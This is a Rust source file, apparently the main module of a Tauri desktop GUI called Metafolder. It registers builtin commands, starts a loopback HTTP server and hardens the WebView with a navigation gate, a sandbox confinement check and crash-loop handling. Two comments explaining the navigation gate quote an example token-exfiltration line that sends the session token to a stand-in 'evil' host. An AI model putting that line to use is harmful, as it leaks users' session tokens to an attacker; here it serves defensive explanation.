//! Metafolder GUI: a Tauri application over the daemon HTTP API (doc "GUI").
//!
//! The Rust side owns all canonical state (workspaces, layout, keybindings,
//! command registry); the Svelte shell in `frontend/` is a thin reflection
//! updated through Tauri events. An Axum server (default port 7524) serves
//! panel-type directories and the scripting API.

pub mod bash_complete;
mod blocking_client;
pub mod command_classes;
pub mod command_registry;
pub mod commands;
pub mod config;
pub mod config_files;
pub mod daemon_proxy;
pub mod diagnostics;
#[cfg(test)]
mod doc_gen;
pub mod documents;
pub mod duplicates;
pub mod events;
pub mod file_kind;
pub mod fs_commands;
pub mod fs_path;
pub mod history;
pub mod ignore;
pub mod keybindings;
pub mod macros;
pub mod media_brands;
pub mod media_support;
pub mod moving;
pub mod notifier;
pub mod order;
pub mod orphan;
pub mod proc;
pub mod recent;
pub mod reconcile;
pub mod reencoding;
pub mod repo_init;
pub mod sandbox;
pub mod saved_workspaces;
pub mod server;
pub mod shell_exec;
#[cfg(unix)]
pub mod shell_session;
/// The persistent shell is bash over pipes, FIFOs and process groups: off Unix
/// a session that runs nothing, and says so (doc "Platform").
#[cfg(not(unix))]
#[path = "shell_session_unsupported.rs"]
pub mod shell_session;
pub mod slow;
pub mod state;
pub mod sync;
pub mod tag;
pub mod thumbnails;
pub mod trash;
pub mod undo;
pub mod work_context;

use command_registry::CommandRegistry;
use config::ConfigDir;
use keybindings::CompiledBinding;
use notifier::FrontendNotifier;
use state::GuiState;
use std::sync::{Arc, Mutex};
use tauri::Emitter;

/// Startup options, from CLI flags. Each is an optional override of the
/// corresponding `config.toml` setting (which itself defaults sensibly).
pub struct Options {
    pub gui_port: Option<u16>,
    pub daemon_port: Option<u16>,
    /// Run with an unsandboxed WebView (development escape hatch — see the
    /// flag's help in `main.rs`). The media helpers stay sandboxed regardless:
    /// they fail closed on their own.
    pub allow_unsandboxed_webview: bool,
    /// Decode media in the web view rather than with the sandboxed helpers
    /// (doc "Decoding media in the web view"). What every other system does;
    /// on Linux a development switch, so the tests run that path here.
    pub decode_in_webview: bool,
}

/// Production notifier: forwards engine events to the WebView.
struct TauriNotifier(tauri::AppHandle);

impl FrontendNotifier for TauriNotifier {
    fn emit(&self, event: &str, payload: serde_json::Value) {
        let _ = self.0.emit(event, payload);
    }
}

/// Emits the compiled keybinding table to the frontend.
pub(crate) fn push_keybindings(gui: &GuiState, compiled: &[CompiledBinding]) {
    gui.notify(events::KEYBINDINGS_CHANGED, serde_json::json!({ "bindings": compiled }));
}

/// Shell builtins shown in the command input autocomplete (doc
/// "GUI command"). Handlers live in the frontend dispatcher.
fn register_builtins(registry: &CommandRegistry) {
    // The `log` column controls whether an invocation is echoed to the
    // message panel. Basic editing primitives (which fire on nearly every
    // keystroke) opt out to keep the log readable.
    for (name, label, log) in [
        ("command-input:focus", "Focus the command input (command / bash mode)", false),
        ("editing:unfocus", "Leave the focused text input", false),
        ("editing:validate", "Record the focused text input in its history and leave it", false),
        ("editing:discard", "Clear and leave the focused text input", false),
        ("editing:confirm", "Confirm the focused text input", false),
        ("editing:goto", "Move the cursor to the line start / line end", false),
        ("editing:uppercase", "Put the selected text of the focused text input in capitals", false),
        ("editing:clear-line-end", "Clear the focused text input from the cursor to the line end", false),
        ("completion:cycle", "Cycle the prompt's completion views (forward / back)", false),
        ("history:prev", "Recall the previous entry of a text field's input history", false),
        ("history:next", "Recall the next entry of a text field's input history", false),
        ("history:last", "Go to the newest end of a text field's input history, or a panel's", false),
        ("history:search", "Search a text field's input history", false),
        ("workspace:new", "Create a workspace and show it in both slots", true),
        ("workspace:fork", "Open a copy of this workspace in a new tab", true),
        ("workspace:send", "Write a variable into a workspace, by id", true),
        ("workspace:close", "Close the focused slot's workspace", true),
        ("workspace:rename", "Rename the focused slot's workspace", true),
        ("workspace:save", "Save this workspace's layout, or its work too, in its repository", true),
        ("workspace:open", "Open a saved workspace here or in a new workspace", true),
        ("workspace:set-default", "Make a saved workspace the repository's default", true),
        ("workspace:unset-default", "Leave the repository without a default workspace", true),
        ("workspace:delete-saved", "Delete a saved workspace of the repository", true),
        ("workspace:goto", "Move both panels to workspace number N", true),
        ("workspace:next", "Move to the next workspace (`slot`: the focused slot only)", true),
        ("workspace:prev", "Move to the previous workspace (`slot`: the focused slot only)", true),
        ("panel:split", "Show the second panel slot", true),
        ("panel:unsplit", "Hide the non-focused panel slot", true),
        ("panel:hide", "Hide the focused panel slot", true),
        ("panel:toggle", "Toggle a layout flag (split / fullscreen)", true),
        ("panel:focus", "Focus a panel slot (next / left / right)", true),
        ("panel:open", "Open a panel type here, in the other slot, or in a new workspace", true),
        ("panel:swap", "Exchange the two slots' panel types", true),
        ("slot:show", "Show a panel type in a named slot, and in a viewer a file", false),
        ("message:clear", "Clear the workspace message log", true),
        ("shell:clear", "Clear the workspace shell log", true),
        ("status:clear", "Clear the status bar message", false),
        (
            "config:reload",
            "Re-read user configuration without a restart (keybindings / style / grammar / commands / all)",
            true,
        ),
        ("devtools:open", "Open the WebKit web inspector", true),
        ("quit", "Exit the GUI", true),
        ("daemon:set-url", "Point the GUI at another daemon URL", true),
        ("repos:open", "Open the repository panel in the focused slot", true),
        ("file:open-with", "Open the selected file or folder with an external program", true),
        ("script:run", "Run an installed helper script", true),
        ("reconcile:run", "Reconcile the active repository with the filesystem", true),
        (
            "mf:duplicate",
            "Scan the active repository for byte-identical files (mf duplicate scan)",
            true,
        ),
        (
            "mf:watch-activity",
            "Start the active repository's watcher event counts over (mf watch activity --reset)",
            true,
        ),
        (
            "orphan:detect",
            "Mark the active repository's orphaned metarecords orphan = true (mf orphan detect)",
            true,
        ),
        (
            "mf:order",
            "Number the selected folder's (or selected file's folder's) direct children",
            true,
        ),
        (
            "mf:move",
            "Move the selected metarecords, or the list's query, and their files to another repository (mf move)",
            true,
        ),
        ("ignore:list", "Show the ignore presets and the target directory's patterns", true),
        ("ignore:add", "Append an ignore preset's patterns to the target directory", true),
        ("ignore:remove", "Remove an ignore preset's patterns from the target directory", true),
        ("ignore:set", "Replace the target directory's ignore set with a preset", true),
        ("log:undo", "Undo a log context of the newest change you made (asked when there are several)", true),
        ("log:redo", "Take back a log context of the newest undo (asked when there are several)", true),
        (
            "log:rollback",
            "Go back to a time: revert the changes you made since (not the watcher's)",
            true,
        ),
        (
            "context:set",
            "Open a work context on the active repository: every later change is written in it",
            true,
        ),
        ("context:unset", "Close the active repository's work context", true),
        ("answer:send", "Resolve the pending script input wait", true),
        ("script-keys:toggle", "Give the script's keys back to the GUI, or take them again", true),
        // Macros (doc "Macros"): kept out of the message log, and out of the
        // macro being recorded, so a recording replays what it recorded.
        ("macro:toggle-recording", "Start recording a macro, or stop and keep it", false),
        ("macro:ask", "In a question while recording: ask it again each time the macro runs", false),
        ("macro:run", "Run the last recorded macro", false),
        ("macro:save", "Save the last recorded macro as a user command, user:<name>", false),
        ("script:stop", "Ask the running script to stop (the one asking, by default)", true),
        ("script:kill", "Kill the running script outright (the one asking, by default)", true),
        (
            "media:reencode",
            "Re-encode the checked videos (or the one shown) that play badly, each beside its original",
            true,
        ),
        (
            "job:stop",
            "Stop a long command of the GUI's (the newest that can be, by default)",
            true,
        ),
        ("pick:confirm", "Confirm the value picker's selection", true),
        ("pick:cancel", "Cancel the value picker", true),
        // Generic panel commands (doc "Generic panel commands"): one command
        // for every panel providing what it needs, the panel named first (a
        // panel type, or `self`). `log=false` for the moves: a keystroke-level
        // action, like stepping through find matches.
        ("cursor:next", "Move a panel's cursor down one row (self / a panel type)", false),
        ("cursor:prev", "Move a panel's cursor up one row (self / a panel type)", false),
        ("cursor:first", "Move a panel's cursor to the first row (self / a panel type)", false),
        ("cursor:last", "Move a panel's cursor to the last row (self / a panel type)", false),
        (
            "cursor:find",
            "Move a panel's cursor to a row named in the command input (select / walk)",
            true,
        ),
        ("cursor:descend", "Take a panel into the row under its cursor (self / a panel type)", true),
        ("cursor:parent", "Take a panel up one level (self / a panel type)", true),
        ("cursor:root", "Take a panel to its top level (self / a panel type)", true),
        ("view:refresh", "Read what a panel shows again (self / a panel type)", true),
        ("view:zoom", "Zoom a panel in, out or back to 100 % (self / a panel type)", false),
        // The file commands (doc "File commands"): generic too, on the files
        // a panel designates or the folder it shows.
        ("file:trash", "Send a panel's files to the trash, metarecords with them (self / a panel type)", true),
        ("file:rename", "Rename the file a panel designates (self / a panel type)", true),
        ("file:record", "Give a panel's files their metarecord (self / a panel type)", true),
        ("file:new", "Create a folder or a file in the folder a panel shows (self / a panel type)", true),
        (
            "clipboard:paste",
            "Paste the file clipboard in the folder holding a panel's selection (self / a panel type)",
            true,
        ),
        (
            "clipboard:copy",
            "Copy a panel's checked files, or the one under its cursor (self / a panel type)",
            true,
        ),
        (
            "clipboard:cut",
            "Cut a panel's checked files, or the one under its cursor (self / a panel type)",
            true,
        ),
        ("clipboard:clear", "Empty the file clipboard", true),
        // Find in panel (doc "Find in a panel"). `log=false`: stepping
        // through matches is a keystroke-level action, not a command worth a
        // message-log line.
        ("find:open", "Find text in the focused panel (optional text)", false),
        ("find:next", "Go to the next find match", false),
        ("find:prev", "Go to the previous find match", false),
        ("find:close", "Close the find bar", false),
        // The bars that stay once shown (doc "Status bar and task bar").
        ("bar:toggle", "Hide the task bar or the question bar, or show it again", false),
        // Hints (doc "Hints").
        ("hints:open", "Label what can be clicked in the focused panel; typing a label activates it", false),
        // Help (doc "In-app help"). `log=false`: the help-cursor drives these on
        // every click, which would otherwise flood the message log.
        ("help:open", "Open help for a topic", false),
        ("help:command", "Open help for a command (asks which)", false),
        ("help:cursor", "Click an element to open its help", false),
        ("help:key", "Describe the command a key runs (press the key)", false),
    ] {
        registry.register_builtin(name, label, log);
    }
}

/// Builds and runs the Tauri application; blocks until the window closes.
/// Closes the two holes a fresh WebView leaves open, on the one platform whose
/// WebView we can reach into.
///
/// The navigation gate every platform has: the web view navigates only to the
/// app's own origins (`sandbox::is_local_navigation`). On Linux `harden_webview`
/// keeps WebKitGTK's own, which sees new-window requests too; elsewhere a new
/// window is refused by the toolkit, no handler being set.
fn navigation_gate(gui_port: u16) -> tauri::plugin::TauriPlugin<tauri::Wry> {
    tauri::plugin::Builder::new("navigation-gate")
        .on_navigation(move |_webview, url| {
            let allowed = sandbox::is_local_navigation(url.as_str(), gui_port);
            if !allowed {
                eprintln!("metafolder-gui: blocked a navigation out of the app: {url}");
            }
            allowed
        })
        .build()
}

/// Navigation, first: the CSP stops the web realm from *fetching* anything
/// remote, but no CSP directive governs navigation — a `location.href =
/// 'https://evil/?' + token` would still leave, carrying the session token in
/// the URL. Any navigation outside the app's own origins is refused, so the
/// WebView has no route to the internet at all.
///
/// Crash recovery, second: the shell and every panel share one web process, so a
/// WebKit crash (a GStreamer failure in a media pipeline, say) would leave the
/// window frozen on its last frame. Rust owns all canonical state, so reloading
/// the shell loses nothing — but a second crash shortly after a reload means the
/// reload re-triggers it, so we stop there rather than loop.
#[cfg(target_os = "linux")]
fn harden_webview(tauri_app: &tauri::App, gui_port: u16) {
    if let Some(window) = tauri::Manager::get_webview_window(tauri_app, "main") {
        let _ = window.with_webview(move |webview| {
            use webkit2gtk::glib::object::Cast;
            use webkit2gtk::{
                NavigationPolicyDecisionExt, PolicyDecisionExt, PolicyDecisionType, URIRequestExt,
                WebViewExt,
            };

            // The CSP stops the web realm from *fetching* anything
            // remote, but no CSP directive governs navigation: a
            // `location.href = 'https://evil/?' + token` would still
            // leave, carrying the session token in the URL. Refuse any
            // navigation outside the app's own origins, so the WebView
            // has no route to the internet at all.
            webview.inner().connect_decide_policy(move |_webview, decision, kind| {
                if !matches!(
                    kind,
                    PolicyDecisionType::NavigationAction | PolicyDecisionType::NewWindowAction
                ) {
                    return false; // a response decision: not ours
                }
                let uri = decision
                    .clone()
                    .downcast::<webkit2gtk::NavigationPolicyDecision>()
                    .ok()
                    .and_then(|navigation| navigation.navigation_action())
                    .and_then(|action| action.request())
                    .and_then(|request| request.uri())
                    .map(|uri| uri.to_string());
                // An unreadable target is refused, like a remote one.
                let allowed =
                    uri.as_deref().is_some_and(|uri| sandbox::is_local_navigation(uri, gui_port));
                if !allowed {
                    eprintln!(
                        "metafolder-gui: blocked a navigation out of the app: {}",
                        uri.as_deref().unwrap_or("<unreadable>")
                    );
                    decision.ignore();
                    return true; // handled: the navigation is dropped
                }
                false
            });

            // Every URL the web realm loads is on loopback — `/fsraw` and
            // `/thumbnail` carrying the session token in the query string
            // among them. WebKit otherwise honours the system proxy settings,
            // loopback included, and would send those URLs to the proxy.
            if let Some(manager) = webview.inner().website_data_manager() {
                use webkit2gtk::WebsiteDataManagerExt;
                manager.set_network_proxy_settings(webkit2gtk::NetworkProxyMode::NoProxy, None);
            }

            // The web process is confined by WEBKIT_FORCE_SANDBOX, set
            // in `sandbox::preflight`. Not by
            // `WebContext::set_sandbox_enabled`: by the time Tauri hands
            // us the webview the web process is already running, and
            // WebKit aborts the app ("sandboxing cannot be changed after
            // subprocesses were spawned"). The env var is read earlier,
            // when the process is spawned.
            let last_crash = std::cell::Cell::new(None::<std::time::Instant>);
            webview.inner().connect_web_process_terminated(move |webview, reason| {
                let now = std::time::Instant::now();
                let rapid = last_crash
                    .get()
                    .is_some_and(|previous| now - previous < std::time::Duration::from_secs(10));
                last_crash.set(Some(now));
                if rapid {
                    eprintln!(
                        "metafolder-gui: web process terminated again \
                             ({reason:?}); not reloading (crash loop)"
                    );
                    return;
                }
                eprintln!(
                    "metafolder-gui: web process terminated ({reason:?}); \
                         reloading the shell"
                );
                webview.reload();
            });
        });
    }
}

/// Checks, once the WebView has had time to spawn its web process, that the
/// process really is confined.
///
/// Enabling the sandbox is one thing; being confined is another. If the web
/// process shares our namespaces, a crafted image or video would be decoded with
/// our privileges — so we refuse to keep running rather than present a window
/// that looks safe. An inconclusive probe (no web process found, unreadable
/// namespace) says nothing and is ignored.
#[cfg(target_os = "linux")]
fn spawn_confinement_probe(allow_unsandboxed: bool) {
    std::thread::spawn(move || {
        std::thread::sleep(std::time::Duration::from_secs(5));
        if allow_unsandboxed {
            return;
        }
        if sandbox::web_process_status() == sandbox::WebProcess::Unconfined {
            eprintln!(
                "metafolder-gui: WebKit's web process is not sandboxed — it would \
                 decode untrusted media (images, video) with your full privileges. \
                 Refusing to run."
            );
            std::process::exit(1);
        }
    });
}

/// Polls the daemon for reachability and drains its diagnostics feed
/// (doc "Connection to the daemon").
fn spawn_health_polling(
    daemon: Arc<daemon_proxy::DaemonProxy>,
    gui: Arc<GuiState>,
    interval: std::time::Duration,
) {
    tauri::async_runtime::spawn(async move {
        loop {
            // Only drain diagnostics from a daemon we can reach; a failed probe
            // would only produce a failed feed request.
            if daemon.check_health(&gui).await {
                daemon.drain_diagnostics(&gui).await;
            }
            tokio::time::sleep(interval).await;
        }
    });
}

/// Serves panel assets, `/fsraw` and the scripting API on the loopback port.
///
/// The port is fixed by `config.toml` (the CLI reads the same file), so a
/// failure to bind it is reported and left at that — there is no fallback port
/// to move to, and nothing to write it down in.
fn spawn_http_server(state: server::ServerState, token: Arc<str>, port: u16) {
    tauri::async_runtime::spawn(async move {
        let router = server::build_router_authenticated(state, token, port);
        let address = std::net::SocketAddr::from(([127, 0, 0, 1], port));
        match tokio::net::TcpListener::bind(address).await {
            Ok(listener) => {
                if let Err(error) = axum::serve(listener, router).await {
                    eprintln!("metafolder-gui: HTTP server failed: {error}");
                }
            }
            Err(error) => eprintln!("metafolder-gui: cannot bind 127.0.0.1:{port}: {error}"),
        }
    });
}

/// The value, or a fatal exit printing the error.
///
/// Every start-up step below takes this shape: the configuration is installed by
/// `metafolder-sync-config`, and a missing or invalid piece of it has no usable
/// fallback (doc "No runtime fallback"). Refusing to start says so once,
/// where a default would hide it until something behaved oddly hours later.
fn or_exit<T, E: std::fmt::Display>(result: Result<T, E>) -> T {
    match result {
        Ok(value) => value,
        Err(error) => {
            eprintln!("metafolder-gui: {error}");
            std::process::exit(1);
        }
    }
}

pub fn run(options: Options) {
    // Untrusted media (any image or video the panels display, thumbnail or
    // probe) is decoded by C libraries with a long history of memory-safety
    // bugs. Every decoder must run sandboxed — the WebView's web process and
    // the ffmpeg/gst-discoverer helpers alike, all of which need a working
    // bubblewrap. Verified *first*, and fatal: rendering a crafted file
    // unconfined is not a degraded feature, it is a hole. This also sets
    // WEBKIT_FORCE_SANDBOX, which must precede the WebView's creation.
    if let Err(error) = sandbox::preflight(options.allow_unsandboxed_webview) {
        eprintln!("metafolder-gui: {error}");
        std::process::exit(1);
    }
    if options.allow_unsandboxed_webview {
        eprintln!(
            "metafolder-gui: WARNING --allow-unsandboxed-webview: images and video are \
             decoded with your full privileges; a crafted file can take over the session. \
             Development only."
        );
    }

    let config =
        Arc::new(ConfigDir::default_location().expect("cannot resolve the user config directory"));

    let registry = Arc::new(CommandRegistry::new());
    register_builtins(&registry);
    // The configuration is installed by `metafolder-sync-config`; a missing or
    // invalid file is fatal (doc "No runtime fallback").
    let keybindings = or_exit(config.load_keybindings());
    // Read again whenever the keybindings panel asks; checked here so that a
    // missing or malformed file fails like the others.
    or_exit(config.load_command_classes());
    let style = or_exit(config.load_style());
    // The simplified-query grammar (shared, in core): expansion is done locally
    // by the GUI backend, never proxied to the daemon (doc "Why expansion runs in the client").
    let grammar = or_exit(metafolder_core::simplified::load::load_source());
    // The user's command module is read by the WebView, not here, so this is a
    // presence check: a missing file must fail the way every other missing
    // configuration file does, before a window exists. A file that is present
    // but does not parse can only be caught by the shell, which refuses to
    // finish booting and shows the JavaScript error (doc "User commands").
    or_exit(config.load_commands_js());
    or_exit(config.load_user_commands_js());
    or_exit(config.load_macros_js());

    // GUI settings (config.toml), with the CLI flags as optional overrides.
    // A missing config file is fatal (doc "No runtime fallback").
    let gui_config = or_exit(config.load_config());
    let gui_port = options.gui_port.unwrap_or(gui_config.gui_port);
    let page_sizes = gui_config.page_size.clone();
    let ref_seeds = gui_config.ref_seeds.clone();
    let completion = gui_config.completion.clone();
    let tag = gui_config.tag.clone();
    let open_with = gui_config.open_with.clone();
    let settings = gui_config.settings.clone();
    let panel_settings = gui_config.panels.clone();
    let panel_defaults = gui_config.panel_defaults.clone();
    let health_poll_interval = settings.daemon_health_poll();
    let daemon_port = options.daemon_port.unwrap_or(gui_config.daemon_port);
    let daemon_url = format!("http://127.0.0.1:{daemon_port}");
    let daemon = Arc::new(daemon_proxy::DaemonProxy::with_slow_threshold(
        daemon_url,
        settings.slow_operation_threshold_ms,
    ));

    // Session token (doc "Session tokens"): gates the GUI server's sensitive routes and
    // is handed to the WebView through the initial state.
    let gui_token: Arc<str> = or_exit(
        metafolder_core::auth::ensure_token("gui")
            .map_err(|error| format!("cannot establish the session token: {error}")),
    )
    .into();

    // The WebView's CSP, its loopback sources narrowed to the GUI server's
    // port — known only now, from `config.toml` (`sandbox::csp_for_port`).
    let mut context = tauri::generate_context!();
    let narrowed = context
        .config()
        .app
        .security
        .csp
        .as_ref()
        .map(|csp| sandbox::csp_for_port(&csp.to_string(), gui_port));
    context.config_mut().app.security.csp = narrowed.map(tauri::utils::config::Csp::Policy);

    tauri::Builder::default()
        .plugin(navigation_gate(gui_port))
        .setup(move |tauri_app| {
            let notifier = Arc::new(TauriNotifier(tauri_app.handle().clone()));
            let gui = Arc::new(GuiState::new(notifier));
            gui.set_script_env(gui_port, daemon_port);
            // The slot headers show the work context in force on their
            // repository (doc "The GUI's work context").
            let weak = Arc::downgrade(&gui);
            work_context::on_change(move || {
                if let Some(gui) = weak.upgrade() {
                    gui.refresh_workspaces();
                }
            });
            let keybindings = Arc::new(Mutex::new(keybindings));
            let input = Arc::new(server::input_wait::InputWait::new());
            let command_wait = Arc::new(server::command_wait::CommandWait::new());
            let bench = Arc::new(server::bench::BenchBuffer::new());
            let app = Arc::new(commands::App {
                gui: gui.clone(),
                registry,
                config: config.clone(),
                keybindings: keybindings.clone(),
                style: Mutex::new(style),
                grammar: Mutex::new(grammar),

                gui_port,
                page_sizes: page_sizes.clone(),
                ref_seeds: ref_seeds.clone(),
                completion: completion.clone(),
                tag: tag.clone(),
                open_with: open_with.clone(),
                settings: settings.clone(),
                panel_settings: panel_settings.clone(),
                panel_defaults: panel_defaults.clone(),
                daemon: daemon.clone(),
                input: input.clone(),
                commands: command_wait.clone(),
                bench: bench.clone(),
                gui_token: gui_token.clone(),
            });
            tauri::Manager::manage(tauri_app, app);

            // The WebView is not safe as handed to us: it can navigate out of the
            // app, and a web-process crash freezes the window.
            #[cfg(target_os = "linux")]
            harden_webview(tauri_app, gui_port);

            #[cfg(target_os = "linux")]
            spawn_confinement_probe(options.allow_unsandboxed_webview);
            spawn_health_polling(daemon.clone(), gui.clone(), health_poll_interval);
            // Off Linux no helper decodes: the web view does (doc "Decoding
            // media in the web view").
            let decode_in_webview = options.decode_in_webview || cfg!(not(target_os = "linux"));
            media_brands::set_decode_in_webview(decode_in_webview);
            spawn_http_server(
                server::ServerState {
                    config: config.clone(),
                    gui: gui.clone(),
                    daemon: daemon.clone(),
                    keybindings,
                    input,
                    commands: command_wait,
                    bench,
                    repo_list_cache_ttl: settings.repo_list_cache_ttl(),
                    video_thumbnail_percent: settings.video_thumbnail_percent,
                    decode_in_webview,
                },
                gui_token.clone(),
                gui_port,
            );
            Ok(())
        })
        .on_window_event({
            move |window, event| {
                // Asked of the frontend, which knows of the edits in progress
                // (doc "Edits in progress"); it answers with `quit`.
                if let tauri::WindowEvent::CloseRequested { api, .. } = event {
                    if commands::CLOSE_GUARDED.load(std::sync::atomic::Ordering::Relaxed) {
                        api.prevent_close();
                        let _ = tauri::Emitter::emit(window, "close-asked", ());
                    }
                }
                if let tauri::WindowEvent::Destroyed = event {
                    let handle = tauri::Manager::app_handle(window);
                    let app: tauri::State<'_, Arc<commands::App>> = tauri::Manager::state(handle);
                    // Pending script waits resolve with "closed".
                    app.input.close_all();
                    app.commands.close_all();
                }
            }
        })
        .invoke_handler(tauri::generate_handler![
            commands::get_initial_state,
            commands::workspace_new,
            commands::workspace_create,
            commands::workspace_send,
            commands::workspace_fork,
            commands::workspace_close,
            commands::close_guard_ready,
            commands::workspace_close_ws,
            commands::workspace_rename,
            commands::tab_assign,
            commands::workspace_next_in_slot,
            commands::workspace_prev_in_slot,
            commands::workspace_goto,
            commands::workspace_next,
            commands::workspace_prev,
            commands::panel_split,
            commands::panel_unsplit,
            commands::panel_split_toggle,
            commands::slot_hide,
            commands::panel_focus_next,
            commands::focus_slot,
            commands::panel_set_type,
            commands::panel_swap,
            commands::global_get_var,
            commands::global_send,
            commands::global_vars,
            commands::ws_get_var,
            commands::ws_set_var,
            commands::txn_begin,
            commands::txn_flush,
            commands::txn_end,
            commands::ws_vars,
            commands::adopt_repo,
            commands::list_commands,
            commands::register_command,
            commands::script_keys_toggle,
            commands::script_stop,
            commands::suggest_keybinding,
            commands::get_compiled_keybindings,
            commands::keybinding_entries,
            commands::check_keybinding_entry,
            commands::save_keybinding_entry,
            commands::remove_keybinding_entry,
            commands::check_keybinding_variable,
            commands::set_keybinding_variable,
            commands::config_info,
            fs_commands::fs_read_dir,
            fs_commands::fs_stat,
            fs_commands::fs_exists,
            fs_commands::fs_home_dir,
            fs_commands::fs_mkdir,
            fs_commands::fs_create_file,
            fs_commands::fs_write_text,
            fs_commands::fs_move,
            fs_commands::fs_copy,
            fs_commands::fs_delete,
            commands::history_read,
            commands::history_append,
            commands::history_append_field,
            commands::recent_read,
            commands::recent_touch,
            commands::list_scripts,
            shell_exec::run_shell,
            shell_exec::shell_input,
            shell_exec::shell_interrupt,
            shell_exec::shell_cwd,
            bash_complete::bash_complete,
            commands::daemon_request,
            commands::command_begin,
            commands::command_end,
            commands::daemon_abort,
            commands::daemon_set_url,
            commands::parse_query,
            commands::expand_query,
            commands::grammar_source,
            commands::config_reload,
            commands::register_user_command,
            commands::forget_user_commands,
            reconcile::reconcile_run,
            duplicates::duplicate_scan,
            orphan::orphan_detect,
            orphan::orphan_count,
            orphan::orphan_delete,
            sync::sync_status,
            sync::sync_link,
            sync::sync_unlink,
            sync::sync_plan,
            sync::sync_run,
            sync::sync_show,
            repo_init::repo_init,
            order::order_run,
            moving::move_run,
            reencoding::media_reencode,
            reencoding::media_reencode_stop,
            tag::tag_answer,
            ignore::ignore_presets,
            ignore::ignore_current,
            ignore::ignore_apply,
            ignore::ignore_write,
            trash::trash_list,
            trash::trash_selected_metarecord,
            trash::trash_path,
            trash::trash_query_metarecords,
            trash::trash_restore,
            trash::trash_remove,
            trash::trash_empty,
            undo::log_navigate,
            saved_workspaces::saved_workspace_list,
            saved_workspaces::saved_workspace_save,
            saved_workspaces::saved_workspace_open,
            saved_workspaces::saved_workspace_set_default,
            saved_workspaces::saved_workspace_unset_default,
            saved_workspaces::saved_workspace_delete,
            work_context::context_set,
            work_context::context_unset,
            work_context::context_active,
            work_context::context_pending,
            work_context::context_resume,
            undo::log_candidates,
            undo::log_revert,
            undo::log_rollback_plan,
            undo::log_rollback,
            commands::answer_send,
            commands::pick_start,
            commands::pick_confirm,
            commands::pick_cancel,
            commands::ref_seed,
            commands::label_separator,
            commands::open_with_programs,
            commands::command_done,
            commands::bench_record,
            commands::prompt_resolve,
            commands::panel_ready,
            commands::slot_show_target,
            commands::event_barrier,
            commands::macro_save,
            commands::post_status,
            commands::get_messages,
            commands::clear_messages,
            commands::append_message,
            commands::get_shell_log,
            commands::clear_shell,
            commands::open_devtools,
            commands::set_fullscreen,
            commands::quit,
        ])
        .run(context)
        .expect("error while running the metafolder GUI");
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_devtools_open_is_a_builtin() {
        let registry = CommandRegistry::new();
        register_builtins(&registry);
        let def = registry.get("devtools:open").expect("devtools:open registered");
        assert_eq!(def.owner, None);
    }

    #[test]
    fn test_panel_hide_is_a_builtin() {
        let registry = CommandRegistry::new();
        register_builtins(&registry);
        assert!(registry.get("panel:hide").is_some(), "panel:hide registered");
    }

    #[test]
    fn test_workspace_and_fullscreen_commands_are_builtins() {
        let registry = CommandRegistry::new();
        register_builtins(&registry);
        for name in ["workspace:next", "workspace:prev", "workspace:goto", "panel:toggle"] {
            assert!(registry.get(name).is_some(), "{name} registered");
        }
        // The parameter-in-name form is gone.
        assert!(registry.get("workspace:goto-N").is_none());
    }

    #[test]
    fn test_help_commands_are_builtins() {
        // The help commands must exist before the help panel is ever mounted
        // (panel commands only register at mount), so they are shell builtins.
        let registry = CommandRegistry::new();
        register_builtins(&registry);
        for name in ["help:open", "help:command", "help:cursor", "help:key"] {
            let def = registry.get(name).unwrap_or_else(|| panic!("{name} registered"));
            assert_eq!(def.owner, None, "{name} is a builtin");
        }
        // The bare `help` was `help:open` under a second name.
        assert!(registry.get("help").is_none());
    }
}
